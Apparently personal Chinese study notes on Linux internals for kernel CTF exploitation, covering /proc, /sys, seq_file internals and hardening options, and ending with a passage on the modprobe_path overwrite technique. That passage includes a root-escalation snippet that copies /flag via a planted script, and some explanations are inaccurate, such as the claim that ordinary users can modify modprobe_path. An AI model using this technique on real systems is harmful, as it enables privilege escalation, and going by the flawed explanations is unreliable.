- **内核参数访问**：`/proc`目录允许用户和应用程序访问和修改内核参数。例如，`/proc/sys`目录下的文件可以用来动态调整内核的行为。
- **进程信息**：对于系统上的每个进程，`/proc`都有一个以进程ID命名的子目录，例如`/proc/1234`。这些目录包含了关于各个进程的详细信息，如内存映射、打开的文件描述符、进程状态等。
- **系统信息**：`/proc`目录提供了关于系统硬件和配置的信息，例如CPU信息（`/proc/cpuinfo`）、内存信息（`/proc/meminfo`）、分区表（`/proc/partitions`）等。

### `/proc`目录的特点

- **虚拟的**：`/proc`是一个虚拟文件系统，它存在于内存中，不占用磁盘空间。这意味着其中的文件和目录是由内核动态生成的，以提供关于系统状态的实时信息。
- **可读写**：虽然大多数`/proc`下的文件是只读的，但有些文件是可写的，允许通过直接写入这些文件来修改内核参数。
- **实时性**：`/proc`目录下的信息是实时更新的，反映了当前系统的状态。

### `/proc`目录下的一些重要文件和目录

- **`/proc/cpuinfo`**：显示**CPU的信息**，如型号、核心数、速度等。
- **`/proc/meminfo`**：显示**内存的详细使用信息**，包括总内存、可用内存、缓存等。
- **`/proc/partitions`**：显示系统中**所有分区**的列表。
- **`/proc/sys`**：包含可以**动态调整的内核参数**。通过修改这里的文件，可以改变系统的行为。
- **`/proc/[pid]`**：每个正在运行的进程都有一个对应的目录，目录名为进程的PID。这些目录**包含了关于进程的详细信息**。

### 注意事项

- **安全性**：由于`/proc`目录提供了大量的系统信息和部分内核参数修改能力，恶意程序可能会尝试读取这些信息或修改参数以提升权限或进行攻击。因此，系统管理员需要留意对`/proc`目录的访问控制。
- **性能影响**：频繁地访问或修改某些`/proc`文件可能会对系统性能产生影响，特别是在高负载情况下。

总的来说，`/proc`目录是一个功能强大的工具，为系统管理员和开发者提供了一种方便的方式来监控和调整系统运行时的行为。

## sbin文件

在类Unix操作系统中，`/sbin`目录是一个存放系统管理和维护程序的特殊目录。这个目录包含的程序通常是供系统管理员使用的，而不是普通用户。这些程序包括用于启动、修复、恢复和维护系统的各种工具。与`/bin`目录下的命令相比，`/sbin`目录下的命令更多地关注系统级别的操作和维护任务。以下是对`/sbin`目录的详细解释：

### `/sbin`目录的作用

- **系统启动和恢复**：`/sbin`目录包含了启动系统所需的重要命令，如`init`、`systemd`或`upstart`。这些是系统初始化和管理服务的核心工具。
- **设备管理**：这个目录下的命令包括用于管理硬件设备的程序，比如`fdisk`、`mkfs`、`fsck`等，它们分别用于分区、格式化和检查文件系统。
- **网络配置**：`/sbin`还包含了配置网络的工具，例如`ifconfig`（尽管在一些现代的Linux发行版中，`ifconfig`已经被`ip`命令替代，并且可能位于`/bin`或`/usr/bin`目录）。
- **系统安全**：包括用于设置和管理系统安全方面的命令，如`iptables`用于配置防火墙规则。

### `/sbin`目录的特点

- **专业性**：与`/bin`目录下的命令相比，`/sbin`目录下的命令更加专业，主要面向系统管理和维护。
- **访问限制**：出于安全考虑，这些命令通常只有root用户或具有相应权限的用户才能执行。这是为了防止普通用户执行可能会影响系统稳定性和安全性的操作。

### 注意事项

- **谨慎使用**：由于`/sbin`目录下的命令具有很高的权限和强大的功能，不当的使用可能会导致系统不稳定甚至数据丢失。因此，只有在清楚命令作用的情况下才使用这些命令。
- **路径问题**：在一些系统中，特别是在非root用户下，`/sbin`目录可能不在默认的环境变量`PATH`中。如果需要执行`/sbin`目录下的命令，可能需要指定完整的路径或临时修改`PATH`变量。

总的来说，`/sbin`目录是类Unix操作系统中非常重要的一个目录，它包含了许多系统级别的管理和维护工具。了解和合理使用这些工具对于系统管理员来说非常重要。

## sys文件

在类Unix操作系统中，`/sys`目录是一个虚拟文件系统，称为sysfs。sysfs提供了一种机制，使得内核空间能够将信息导出到用户空间，从而允许用户空间的程序和用户查询和控制内核中的设备和驱动程序的状态。与`/proc`文件系统相似，`/sys`也不占用磁盘空间，它在系统启动时由内核动态生成。以下是对`/sys`目录的详细解释：

### `/sys`目录的作用

- **设备和驱动程序信息**：`/sys`提供了一种查看和交互式修改与系统硬件设备相关的信息的方法。每个硬件设备在`/sys`中都有一个对应的目录，通过这个目录，可以访问设备的属性、状态以及相关的驱动程序信息。
- **内核对象（kobjects）表示**：sysfs使用内核对象（kobjects）来表示内核中的各种结构，如设备、驱动程序和内核模块。这为用户提供了一种直观的方式来浏览和修改这些对象的属性。
- **系统配置**：除了提供设备信息，`/sys`还允许某些参数的动态修改，这可以影响系统的运行方式和设备的配置。

### `/sys`目录的特点

- **虚拟的**：与`/proc`一样，`/sys`是一个虚拟文件系统，它反映了内核的当前状态，但不占用实际的磁盘空间。
- **结构化**：`/sys`的结构比`/proc`更加直观和有组织，它按照设备类型和功能进行组织，使得查找特定设备或信息更加容易。
- **可读写**：`/sys`中的许多文件不仅可读，也可写。这允许用户或应用程序通过写入这些文件来改变设备的状态或配置。

### `/sys`目录下的一些重要子目录

- **`/sys/block`**：包含系统中所有块设备的信息，如硬盘和光驱。
- **`/sys/class`**：按设备类型组织的设备信息，如`/sys/class/net`包含网络接口的信息。
- **`/sys/devices`**：包含系统中所有设备的层次结构，这是按照物理或逻辑结构组织的。
- **`/sys/module`**：包含当前加载的内核模块信息。

### 注意事项

- **谨慎修改**：虽然`/sys`提供了修改设备配置和参数的能力，但不恰当的修改可能会导致系统不稳定或硬件设备工作异常。因此，在修改`/sys`中的文件之前，应确保了解这些修改的含义和后果。
- **权限**：修改`/sys`中的文件通常需要管理员权限，因为这些更改可能会影响系统的整体运行。

总的来说，`/sys`目录是Linux内核提供的一种强大的机制，用于展示系统硬件信息和配置，它为用户和程序提供了直接与内核交互的能力。

## tmp文件

在类Unix操作系统中，`/tmp`目录是一个用于存放临时文件的特殊目录。这个目录供系统和用户存放在短期内需要的文件，但这些文件随后可能会被删除或丢弃。`/tmp`目录对所有用户都是可写的，因此它是多用户环境下共享临时数据的一个常用位置。以下是对`/tmp`目录的详细解释：

### `/tmp`目录的作用

- **临时数据存储**：`/tmp`提供了一个存储临时数据的地方，这些数据包括但不限于临时文件、处理中的数据文件、缓存文件等。
- **程序执行中间产物**：很多程序在执行过程中会产生临时文件，这些文件用于存储中间结果或日志信息，执行完毕后通常会被删除。
- **用户和应用程序的临时文件**：除了系统进程外，用户启动的应用程序也可能会在`/tmp`中创建临时文件，用于各种临时需求。

### `/tmp`目录的特点

- **易失性**：`/tmp`目录中的数据是易失的，这意味着在系统重启过程中，存储在其中的文件可能会被删除。一些系统在启动时会自动清理`/tmp`目录，而其他系统可能会运行定期的清理任务。
- **安全性**：由于`/tmp`是对所有用户可写的，因此存在一定的安全风险。恶意用户或程序可能会尝试利用`/tmp`目录中的文件执行攻击，或通过创建大量文件耗尽系统资源。
- **权限管理**：系统通常会对`/tmp`目录设置特定的权限和粘滞位（sticky bit），以防止用户删除或修改不属于他们的文件。

### 注意事项

- **定期清理**：由于`/tmp`用于存放临时文件，建议定期清理以释放磁盘空间，尤其是在磁盘空间较小的系统上。
- **安全措施**：在使用`/tmp`时，应该注意安全性，避免在其中存储敏感信息。同时，开发者在创建临时文件时应使用安全的方法，如使用`mktemp`命令或相应的库函数来创建唯一的临时文件名，以减少安全风险。
- **替代方案**：对于需要长期存储的临时文件，应考虑使用其他目录，如用户的主目录下的临时文件夹，或者系统提供的其他临时存储位置，例如`/var/tmp`。与`/tmp`不同，`/var/tmp`在系统重启后通常不会被清空。

总的来说，`/tmp`目录是一个用于存放临时文件的便利位置，但使用时需要注意数据的易失性和安全性问题。合理管理`/tmp`目录对于维护系统的稳定性和安全性非常重要。

# 进程的创建

一个进程的创建可以发生在以下几种情况下：

1. 系统启动： 当计算机系统启动时，会自动创建一个或多个进程作为系统的初始进程。这些初始进程通常是操作系统内核的一部分，负责初始化系统资源、加载驱动程序和启动其他进程。
2. 程序执行： 当执行一个可执行程序时，操作系统会创建一个新的进程来运行该程序。这个新创建的进程称为子进程，而执行程序的进程称为父进程。子进程是父进程的副本，它会继承父进程的代码、数据和资源，并开始执行程序的指令。
3. 调用fork()函数： 通过调用系统调用函数`fork()`，一个进程可以创建一个与自身相同的副本，即父进程和子进程。调用`fork()`函数后，当前进程会复制自身，创建一个全新的进程作为子进程，而原始进程则继续执行。父进程和子进程在调用`fork()`之后同时执行，但是它们可以根据`fork()`的返回值来区分自己的角色。
4. 调用exec()函数： 通过调用系统调用函数`exec()`，一个进程可以加载并执行一个新的可执行程序。`exec()`函数会替换当前进程的代码和数据，并开始执行新程序的指令。使用`exec()`函数创建的进程不是通过复制父进程而创建的，而是直接加载新的程序。

需要注意的是，进程的创建并不是立即发生的，而是在操作系统调度时才会真正创建和执行。操作系统根据调度策略和优先级来决定进程的创建和运行顺序。

# 补充汇编知识

```c
xchg rax rsp：交换rax和rsp的值
dec ebx：ebx自减1
```

# 补充某些保护

- `CONFIG_MEMCG_KMEM`：使得`GFP_KERNEL` 与 `GFP_KERNEL_ACCOUNT` 会从不一样的 `kmalloc-xx` 中进行分配
- `CONFIG_RANDOMIZE_KSTACK_OFFSET`：这使得固定函数调用到内核栈底的偏移值是变化的
- `SLAB_FREELIST_HARDENED`：这使得 freelist 有保护，不能随意控制
- `HARDENED_FREELIST`：该机制通过以下方式提高自由链表的安全性：
  1. 随机化指针：`HARDENED_FREELIST`会对自由链表中的指针进行随机化处理，使攻击者难以预测或修改指针的值。这样可以防止攻击者利用已知的指针偏移或地址来修改自由链表的指针。
  2. 校验和保护：`HARDENED_FREELIST`会使用校验和来验证自由链表中的指针是否被篡改。通过计算和验证校验和，可以检测指针是否被修改，从而防止攻击者对自由链表进行恶意修改。
  3. 隔离和分割：`HARDENED_FREELIST`会将自由链表与其他内存区域进行隔离和分割，以减少攻击者对自由链表的访问和修改机会。这种隔离和分割可以通过物理或虚拟内存布局来实现。
- `RANDOMIZE_FREELIST`：可以提供以下安全性优势：
  1. 防止指针猜测：攻击者通常会尝试猜测或推断自由链表中的指针值，以便修改它们以控制内存分配。通过随机化指针，攻击者无法准确猜测指针的值，从而增加攻击的困难度。
  2. 减少重复利用：某些堆漏洞（如双重释放）可能导致攻击者重复利用自由链表中的已释放内存块。通过随机化自由链表指针，可以降低攻击者成功利用重复利用漏洞的概率。

# 补充某些内核的知识

## GFP_KERNEL

`GFP_KERNEL` 是 Linux 内核中用于内存分配的标志之一，它表示在内核中申请内存时使用的标志。

GFP 代表 “Get Free Page”，它是内核中用于分配页面（Page）的函数 `__alloc_pages()` 和 `kmalloc()` 的标志参数之一。`GFP_KERNEL` 是其中最常用的标志之一，它表示常规的内核内存分配。

使用 `GFP_KERNEL` 标志进行内存分配意味着：

1. 内存分配是针对内核使用的，而不是用户空间。
2. 内存分配是在常规内核上下文中进行的，例如进程上下文或中断上下文。
3. 内存分配是可睡眠的，即如果没有足够的可用内存，调用者可能会被置于睡眠状态，直到有足够的内存可用。

`GFP_KERNEL` 标志通常用于在内核中进行常规的内存分配，例如数据结构的动态分配、缓存的分配等。它提供了一种默认的内存分配策略，适用于大多数内核代码的需求。

## __GFP_HARDWALL

`__GFP_HARDWALL` 是 Linux 内核中的一个内存分配标志，用于在内核中进行内存分配时设置特定的行为。

`__GFP_HARDWALL` 标志的作用是在内存分配过程中强制执行硬壁（hardwall）策略。硬壁策略是一种内存分配的安全机制，用于防止内存资源的过度消耗。

当使用 `__GFP_HARDWALL` 标志进行内存分配时，内核会采取以下行为：

1. 限制内存分配的数量：内核会限制每个进程或上下文中的内存分配数量，以防止资源过度消耗。
2. 强制等待：如果没有足够的可用内存，内核会强制等待，直到有足够的内存可用，而不是尝试其他的内存回收或压缩策略。

通过使用 `__GFP_HARDWALL` 标志，内核可以确保内存分配不会无限制地消耗系统资源，从而提高系统的可靠性和稳定性。这对于关键任务和资源受限环境下的系统特别重要。

## __GFP_NOWARN

`__GFP_NOWARN` 是 Linux 内核中的一个内存分配标志，用于在内核中进行内存分配时设置特定的行为。

`__GFP_NOWARN` 标志的作用是禁止内核在内存分配失败时发出警告或打印错误消息。通常，当内存分配失败时，内核会发出警告或打印错误消息，以提醒开发人员或系统管理员可能存在的问题。

使用 `__GFP_NOWARN` 标志进行内存分配时，内核会执行以下行为：

1. 禁止警告信息：内核不会发出警告或打印错误消息，即使内存分配失败。
2. 返回 NULL 或错误码：内核可能会返回 NULL 指针或特定的错误码，以表示内存分配失败，而不是发出警告消息。

# 一些指令

```shell
ropper --file ./vmlinux --nocolor > g1
sudo ./tiqu.sh bzImage > vmlinux
```

```c
//将 exp 进程绑定至指定核心的模板：
#include <sched.h>

/* to run the exp on the specific core only */
void bind_cpu(int core)   //xp中直接调用该函数，core=0 ........
{
    cpu_set_t cpu_set;

    CPU_ZERO(&cpu_set);
    CPU_SET(core, &cpu_set);
    sched_setaffinity(getpid(), sizeof(cpu_set), &cpu_set);
}
```

## 提取vmlinux的脚本

```sh
#!/bin/sh
# SPDX-License-Identifier: GPL-2.0-only
# ----------------------------------------------------------------------
# extract-vmlinux - Extract uncompressed vmlinux from a kernel image
#
# Inspired from extract-ikconfig
# (c) 2009,2010 Dick Streefland <dick@streefland.net>
#
# (c) 2011      Corentin Chary <corentin.chary@gmail.com>
#
# ----------------------------------------------------------------------

check_vmlinux()
{
	# Use readelf to check if it's a valid ELF
	# TODO: find a better to way to check that it's really vmlinux
	#       and not just an elf
	readelf -h $1 > /dev/null 2>&1 || return 1

	cat $1
	exit 0
}

try_decompress()
{
	# The obscure use of the "tr" filter is to work around older versions of
	# "grep" that report the byte offset of the line instead of the pattern.

	# Try to find the header ($1) and decompress from here
	for	pos in `tr "$1\n$2" "\n$2=" < "$img" | grep -abo "^$2"`
	do
		pos=${pos%%:*}
		tail -c+$pos "$img" | $3 > $tmp 2> /dev/null
		check_vmlinux $tmp
	done
}

# Check invocation:
me=${0##*/}
img=$1
if	[ $# -ne 1 -o ! -s "$img" ]
then
	echo "Usage: $me <kernel-image>" >&2
	exit 2
fi

# Prepare temp files:
tmp=$(mktemp /tmp/vmlinux-XXX)
trap "rm -f $tmp" 0

# That didn't work, so retry after decompression.
try_decompress '\037\213\010' xy    gunzip
try_decompress '\3757zXZ\000' abcde unxz
try_decompress 'BZh'          xy    bunzip2
try_decompress '\135\0\0\0'   xxx   unlzma
try_decompress '\211\114\132' xy    'lzop -d'
try_decompress '\002!L\030'   xxx   'lz4 -d'
try_decompress '(\265/\375'   xxx   unzstd

# Finally check for uncompressed images or objects:
check_vmlinux $img

# Bail out:
echo "$me: Cannot find vmlinux." >&2
```

# 管道

[linux管道pipe详解_linux pipe-CSDN博客](https://blog.csdn.net/oguro/article/details/53841949)

### 管道的概念：

管道是一种最基本的IPC机制，作用于有血缘关系的进程之间，完成数据传递。调用pipe系统函数即可创建一个管道。有如下特质：

1. 其本质是一个伪文件(实为内核缓冲区)
2. 由两个文件描述符引用，一个表示读端，一个表示写端。
3. 规定数据从管道的写端流入管道，从读端流出。

管道的原理: 管道实为内核使用环形队列机制，借助内核缓冲区(4k)实现。

管道的局限性：

① 数据自己读不能自己写。

② 数据一旦被读走，便不在管道中存在，不可反复读取。

③ 由于管道采用半双工通信方式。因此，数据只能在一个方向上流动。

④ 只能在有公共祖先的进程间使用管道。

常见的通信方式有，单工通信、半双工通信、全双工通信。

### pipe函数

创建管道

`int pipe(int pipefd[2]); 成功：0；失败：-1，设置errno`

函数调用成功返回r/w两个文件描述符。无需open，但需手动close。规定：fd[0] → r； fd[1] → w，就像0对应标准输入，1对应标准输出一样。向管道文件读写数据其实是在读写内核缓冲区。

管道创建成功以后，创建该管道的进程（父进程）同时掌握着管道的读端和写端。如何实现父子进程间通信呢？通常可以采用如下步骤：

![img](./images/01.webp)

1. 父进程调用pipe函数创建管道，得到两个文件描述符fd[0]、fd[1]指向管道的读端和写端。
2. 父进程调用fork创建子进程，那么子进程也有两个文件描述符指向同一管道。
3. 父进程关闭管道读端，子进程关闭管道写端。父进程可以向管道中写入数据，子进程将管道中的数据读出。由于管道是利用环形队列实现的，数据从写端流入管道，从读端流出，这样就实现了进程间通信。

# seq_operation结构体

本文档的Copyleft归yfydz所有，使用GPL发布，可以自由拷贝，转载，转载时请保持文档的完整性，严禁用于任何商业用途。
msn: [yfydz_no1@hotmail.com](mailto:yfydz_no1@hotmail.com)
来源：[http://yfydz.cublog.cn](http://yfydz.cublog.cn/)

## 前言

在fs/seq_file.c中定义了关于seq操作的一系列顺序读取的函数，这些函数最早是在2001年就引入了，但以前内核中一直用得不多，而到了2.6内核后，许多/proc的只读文件中大量使用了seq函数处理。

以下内核源码版本为2.6.17.11。

## 2.seq相关数据结构

### 2.1 seq文件结构

```c
struct seq_file {
 char *buf;
 size_t size;
 size_t from;
 size_t count;
 loff_t index;
 loff_t version;
 struct mutex lock;
 struct seq_operations *op;   //主要的利用点，可以打控制流劫持
 void *private;
};
```

struct seq_file描述了seq处理的缓冲区及处理方法，buf是动态分配的，大小不小于PAGE_SIZE，通常这个结构是通过struct file结构中的private_data来指向的。

```c
char *buf：seq流的缓冲区
size_t size：缓冲区大小
size_t from：from指向当前要显示的数据头位置
size_t count：缓冲区中已有的数据长度
loff_t index：数据记录索引值
loff_t version：版本号，是struct file的版本号的拷贝
struct mutex lock：seq锁
struct seq_operations *op：seq操作结构，定义数据显示的操作函数
void *private：私有数据
```

### 2.2 seq操作结构

seq的操作结构比较简单，就是4个操作函数，完成开始、停止、显示和取下一个操作：

```c
/* include/linux/seq_file.h */

struct seq_operations {
 void * (*start) (struct seq_file *m, loff_t *pos);
 void (*stop) (struct seq_file *m, void *v);
 void * (*next) (struct seq_file *m, void *v, loff_t *pos);
 int (*show) (struct seq_file *m, void *v);
};
```

## 3.seq操作函数

seq操作包括以下一系列函数：

```c
int seq_open(struct file *, struct seq_operations *);
```

打开seq流，为struct file分配struct seq_file结构，并定义seq_file的操作；

```c
ssize_t seq_read(struct file *, char __user *, size_t, loff_t *);
```

从seq流中读数据到用户空间，其中循环调用了struct seq_file中的各个函数来读数据；

```c
ssize_t seq_read(struct file *file, char __user *buf, size_t size, loff_t *ppos)
{
 struct seq_file *m = (struct seq_file *)file->private_data;
 size_t copied = 0;
 loff_t pos;
 size_t n;
 void *p;
 int err = 0;

// 先加锁
 mutex_lock(&m->lock);
 /*
 \* seq_file->op->..m_start/m_stop/m_next may do special actions
 \* or optimisations based on the file->f_version, so we want to
 \* pass the file->f_version to those methods.
 *
 \* seq_file->version is just copy of f_version, and seq_file
 \* methods can treat it simply as file version.
 \* It is copied in first and copied out after all operations.
 \* It is convenient to have it as part of structure to avoid the
 \* need of passing another argument to all the seq_file methods.
 */
 m->version = file->f_version;
 /* grab buffer if we didn't have one */
// 如果struct seq_file结构中的缓冲区没有分配的话，
// 分配缓冲，大小为PAGE_SIZE
 if (!m->buf) {
 m->buf = kmalloc(m->size = PAGE_SIZE, GFP_KERNEL);
 if (!m->buf)
  goto Enomem;
 }
 /* if not empty - flush it first */
// count表示当时有多少数据还没有传给用户空间
// 尽量先将这些数据传出
 if (m->count) {
 n = min(m->count, size);
 err = copy_to_user(buf, m->buf + m->from, n);
 if (err)
  goto Efault;
 m->count -= n;
 m->from += n;
 size -= n;
 buf += n;
 copied += n;
 if (!m->count)
  m->index++;
 if (!size)
  goto Done;
 }
// 进行主要传数据过程，缓冲区中至少要有一个记录单位的数据
 /* we need at least one record in buffer */
 while (1) {
// 数据记录的位置
 pos = m->index;
// 初始化操作，返回值为对象相关指针
 p = m->op->start(m, &pos);
 err = PTR_ERR(p);
 if (!p || IS_ERR(p))
  break;
// 执行具体的显示过程
 err = m->op->show(m, p);
 if (err)
  break;
// 当前缓冲区中的实际数据小于缓冲区大小，转到填数据部分
 if (m->count < m->size)
  goto Fill;
// 否则说明一个记录的数据量太大，原来缓冲区大小不够；
// 先停操作，重新分配缓冲区，大小增加一倍，重新操作,
// 要保证缓冲区大小大于一个数据记录的大小
 m->op->stop(m, p);
 kfree(m->buf);
 m->buf = kmalloc(m->size <<= 1, GFP_KERNEL);
 if (!m->buf)
  goto Enomem;
 m->count = 0;
 m->version = 0;
 }
 m->op->stop(m, p);
 m->count = 0;
 goto Done;
Fill:
// 继续读数据到缓冲区
 /* they want more? let's try to get some more */
 while (m->count < size) {
 size_t offs = m->count;
 loff_t next = pos;
 p = m->op->next(m, p, &next);
 if (!p || IS_ERR(p)) {
  err = PTR_ERR(p);
  break;
 }
 err = m->op->show(m, p);
 if (err || m->count == m->size) {
  m->count = offs;
  break;
 }
 pos = next;
 }
// 停seq
 m->op->stop(m, p);
 n = min(m->count, size);
// 将数据拷贝到用户空间
 err = copy_to_user(buf, m->buf, n);
 if (err)
 goto Efault;
 copied += n;
 m->count -= n;
 if (m->count)
 m->from = n;
 else
 pos++;
 m->index = pos;
Done:
 if (!copied)
 copied = err;
 else
 *ppos += copied;
 file->f_version = m->version;
 mutex_unlock(&m->lock);
 return copied;
Enomem:
 err = -ENOMEM;
 goto Done;
Efault:
 err = -EFAULT;
 goto Done;
}
```

```c
loff_t seq_lseek(struct file *, loff_t, int);
```

定位seq流当前指针偏移；

```c
int seq_release(struct inode *, struct file *);
```

释放seq流所分配的动态内存空间，即struct seq_file的buf及其本身；

```c
int seq_escape(struct seq_file *, const char *, const char *);
```

将seq流中需要进行转义的字符转换为8进制数字；

```c
int seq_putc(struct seq_file *m, char c);
```

向seq流中写一个字符

```c
int seq_puts(struct seq_file *m, const char *s);
```

向seq流中写一个字符串

```c
int seq_printf(struct seq_file *, const char *, ...)
 __attribute__ ((format (printf,2,3)));
```

向seq流方式写格式化信息；

```c
int seq_path(struct seq_file *, struct vfsmount *, struct dentry *, char *);
```

在seq流中添加路径信息，路径字符都转换为8进制数。

```c
int seq_release_private(struct inode *, struct file *);
```

释放seq_file的private然后进行seq_release

## 3.用seq流填写/proc文件

以下使用文件/proc/net/ip_conntrack的生成代码来说明seq流的使用：

### 3.1 创立文件

以前2.4版本中使用proc_net_create()来建立/proc/net下的文件，现在使用seq流时要使用proc_net_fops_create()函数来创建，区别在于函数的最后一个参数，proc_net_create()的是一个函数指针，而proc_net_fops_create()的是一个文件操作指针：

```c
proc = proc_net_fops_create("ip_conntrack", 0440, &ct_file_ops);
```

proc_net_fops_create()函数其实也很简单，调用create_proc_entry()函数建立/proc文件项，然后将文件项的操作结构指针指向所提供的文件操作指针：

```c
static inline struct proc_dir_entry *proc_net_fops_create(const char *name,
 mode_t mode, const struct file_operations *fops)
{
 struct proc_dir_entry *res = create_proc_entry(name, mode, proc_net);
 if (res)
 res->proc_fops = fops;
 return res;
}
```

### 3.2 文件操作结构

/proc/net/ip_conntrack所用的文件结构如下：

```c
static struct file_operations ct_file_ops = {
 .owner  = THIS_MODULE,
 .open  = ct_open,
 .read  = seq_read,
 .llseek = seq_lseek,
 .release = seq_release_private,
};
```

可见，结构中除了open()函数是需要自定义外，其他的读、定位、释放函数都可以用seq标准函数。

### 3.3 open函数定义

open函数主要就是调用seq_open()函数将一个struct seq_operations结构和struct file链接起来，如果需要有私有数据的话，需要分配出动态空间作为struct seq_file的私有数据：

```c
static int ct_open(struct inode *inode, struct file *file)
{
 struct seq_file *seq;
 struct ct_iter_state *st;
 int ret;

 st = kmalloc(sizeof(struct ct_iter_state), GFP_KERNEL);
 if (st == NULL)
 return -ENOMEM;
 ret = seq_open(file, &ct_seq_ops);
 if (ret)
 goto out_free;
 seq     = file->private_data;
 seq->private = st;
 memset(st, 0, sizeof(struct ct_iter_state));
 return ret;
out_free:
 kfree(st);
 return ret;
}
```

简单的如exp_open()函数，就只调用seq_open()函数就完了：

```c
static int exp_open(struct inode *inode, struct file *file)
{
 return seq_open(file, &exp_seq_ops);
}
```

### 3.4 seq操作结构

```c
static struct seq_operations ct_seq_ops = {
 .start = ct_seq_start,
 .next = ct_seq_next,
 .stop = ct_seq_stop,
 .show = ct_seq_show
};
```

这个结构就是填写4个操作函数：

start()函数完成读数据前的一些预先操作，通常如加锁，定位数据记录位置等，该函数返回值就是show()函数第二个参数：

```c
static void *ct_seq_start(struct seq_file *seq, loff_t *pos)
{
 read_lock_bh(&ip_conntrack_lock);
 return ct_get_idx(seq, *pos);
}
```

stop()函数完成读数据后的一些恢复操作，如解锁等：

```c
static void ct_seq_stop(struct seq_file *s, void *v)
{
 read_unlock_bh(&ip_conntrack_lock);
}
```

next()函数定位数据下一项：

```c
static void *ct_seq_next(struct seq_file *s, void *v, loff_t *pos)
{
 (*pos)++;
 return ct_get_next(s, v);
}
```

show()函数实现读数据过程，将要输出的数据直接用seq_printf()函数打印到seq流缓冲区中，由seq_printf()函数输出到用户空间：

```c
static int ct_seq_show(struct seq_file *s, void *v)
{
// start()虽然返回的是struct list_head的指针，
// 但struct ip_conntrack_tuple_hash结构的第一
// 项参数就是struct list_head，所以可以进行直接
// 类型转换而不用再计算偏移量
 const struct ip_conntrack_tuple_hash *hash = v;
 const struct ip_conntrack *conntrack = tuplehash_to_ctrack(hash);
 struct ip_conntrack_protocol *proto;

 ASSERT_READ_LOCK(&ip_conntrack_lock);
 IP_NF_ASSERT(conntrack);

 /* we only want to print DIR_ORIGINAL */
 if (DIRECTION(hash))
 	return 0;

 proto = __ip_conntrack_proto_find(conntrack->tuplehash[IP_CT_DIR_ORIGINAL].tuple.dst.protonum);
 IP_NF_ASSERT(proto);
// 以下打印连接和协议信息
 if (seq_printf(s, "%-8s %u %ld ",
    proto->name,
    conntrack->tuplehash[IP_CT_DIR_ORIGINAL].tuple.dst.protonum,
    timer_pending(&conntrack->timeout)
    ? (long)(conntrack->timeout.expires - jiffies)/HZ
    : 0) != 0)
 	return -ENOSPC;

 if (seq_printf(s, "use=%u\n", atomic_read(&conntrack->ct_general.use)))
 	return -ENOSPC;

 	return 0;
}
```

## 结论

seq流函数的使用保证了数据能顺序输出，这也就是/proc只读文件中使用它的最大原因吧。

## @###阅读情况：粗略了解

# modprobe_path覆写

## modprobe_path介绍

`modprobe_path`是用于在`Linux`内核中添加可加载的内核模块，当我们在`Linux`内核中安装或卸载新模块时，就会执行这个程序。他的路径是一个内核全局变量，默认为 `/sbin/modprobe`，可以通过如下命令来查看该值：

```c
cat /proc/sys/kernel/modprobe
-> /sbin/modprobe
```

此外，`modprobe_path`存储在内核本身的`modprobe_path`符号中，且具有可写权限。也即普通权限即可修改该值。

而当内核运行一个错误格式的文件（或未知文件类型的文件）的时候，也会调用这个 `modprobe_path`所指向的程序。如果我们将这个字符串指向我们自己的`sh`文件 ，并使用 `system`或 `execve` 去执行一个未知文件类型的错误文件，那么在发生错误的时候就可以执行我们自己的二进制文件了。其调用流程如下：

```c
（1）do_execve()
（2）do_execveat_common()
（3）bprm_execve()
（4）exec_binprm()
（5）search_binary_handler()
（6）request_module()
（7）call_usermodehelper()
```

那么查看 `__request_module` 源码如下，本质就是调用了 `call_usermodehelper`函数：

```c
int __request_module(bool wait, const char *fmt, ...)
{
    va_list args;
    char module_name[MODULE_NAME_LEN];
    unsigned int max_modprobes;
    int ret;
// char modprobe_path[KMOD_PATH_LEN] = "/sbin/modprobe";
    char *argv[] = { modprobe_path, "-q", "--", module_name, NULL };
    static char *envp[] = { "HOME=/",
                "TERM=linux",
                "PATH=/sbin:/usr/sbin:/bin:/usr/bin",
                NULL }; // 环境变量.
    static atomic_t kmod_concurrent = ATOMIC_INIT(0);
#define MAX_KMOD_CONCURRENT 50    /* Completely arbitrary value - KAO */
    static int kmod_loop_msg;

    va_start(args, fmt);
    ret = vsnprintf(module_name, MODULE_NAME_LEN, fmt, args);
    va_end(args);
    if (ret >= MODULE_NAME_LEN)
        return -ENAMETOOLONG;
    max_modprobes = min(max_threads/2, MAX_KMOD_CONCURRENT);
    atomic_inc(&kmod_concurrent);
    if (atomic_read(&kmod_concurrent) > max_modprobes) {
        /* We may be blaming an innocent here, but unlikely */
        if (kmod_loop_msg++ < 5)
            printk(KERN_ERR
                   "request_module: runaway loop modprobe %s\n",
                   module_name);
        atomic_dec(&kmod_concurrent);
        return -ENOMEM;
    }
    ret = call_usermodehelper(modprobe_path, argv, envp,        // 执行用户空间的应用程序
            wait ? UMH_WAIT_PROC : UMH_WAIT_EXEC);
    atomic_dec(&kmod_concurrent);
    return ret;
}
```

接着查看 `call_usermodehelper`函数源码，该函数用于在内核空间中执行用户空间的程序，并且该程序具有`root`权限。这也保证了我们自己所写的 `sh`文件在被执行时，能执行具有`root`权限的功能，实现提权。

```c
call_usermodehelper(char *path, char **argv, char **envp, enum umh_wait wait);
enum umh_wait {
    UMH_NO_WAIT = -1,       /* don't wait at all */
    UMH_WAIT_EXEC = 0,      /* wait for the exec, but not the process */
    UMH_WAIT_PROC = 1,      /* wait for the process to complete */
 };
```

代码如下所示：

```c
system("echo -ne '#!/bin/sh\n/bin/cp /flag /tmp/flag\n/bin/chmod 777 /tmp/flag' > /tmp/getflag.sh");
system("chmod +x /tmp/getflag.sh");
system("echo -ne '\\xff\\xff\\xff\\xff' > /tmp/fl");
system("chmod +x /tmp/fl");

//changed modprobe_path
system("/tmp/fl")
```

1. 首先创建了一个我们自己的 sh文件 geflag.sh，用于 将 /flag拷贝到 /tmp/flag下，并赋予 /tmp/flag为可读可写可执行权限。然后赋予 /tmp/getflag.sh可执行权限。
2. 随后创建了一个错误格式头的文件 /tmp/fl，并赋予其可执行权限
3. 当我们覆写了 modprobe_path为 /tmp/getflag.sh后，调用 system(“/tmp/fl”)触发错误，随后就能以root权限执行 /tmp/getflag.sh，完成将原本只能 root可读的flag拷贝到 /tmp目录下，并赋予可读权限

此外，我们该如何确定 `modprobe_path`符号的存储地址呢？在内核题目中，通常使用 `cat /proc/kallsyms`来获取符号地址，但是 `modprobe_path`并不在其中。这里我们可以考虑查找引用了`modprobe_path`符号的地址，来获取其地址。而在上面 `__request_module`代码中，即引用了 `modprobe_path`的地址。所以我们可以通过以下方法找到 `modprobe_path`地址：

- 先通过 /proc/kallsyms找到 __request_module地址
